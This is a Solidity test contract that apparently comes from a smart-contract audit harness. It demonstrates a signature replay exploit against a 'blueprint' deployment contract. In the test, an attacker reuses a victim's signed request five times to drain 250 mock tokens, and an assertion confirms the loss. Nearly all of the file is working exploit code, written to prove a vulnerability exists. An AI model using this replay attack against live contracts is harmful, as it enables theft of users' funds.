// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L13_r2 is ExhibitHarness {
    address victim;
    address attacker = address(0xBAD);
    address worker = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    bytes32 pid;
    string constant PROPOSAL = "base64Proposal";
    string constant URL = "app.crestal.network";
    bytes sig;
    bytes32 requestID;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 50);
        mockToken.mint(victim, 1000);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        pid = keccak256("pid");
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, URL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        sig = abi.encodePacked(r, s, v);
    }

    function _createAndPickup() private {
        vm.prank(address(0xBEEF));
        requestID = blueprint.createProjectIDAndDeploymentRequestWithSig(pid, PROPOSAL, URL, sig);
        vm.prank(worker);
        blueprint.submitDeploymentRequest(pid, requestID);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        victim = vm.addr(0xA11CE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setup();
        _createAndPickup();

        uint256 before = mockToken.balanceOf(victim);
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 5; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, PROPOSAL, sig);
        }
        vm.stopPrank();

        assertEq(before - mockToken.balanceOf(victim), 250, "victim drained via replayed signature");
    }
}
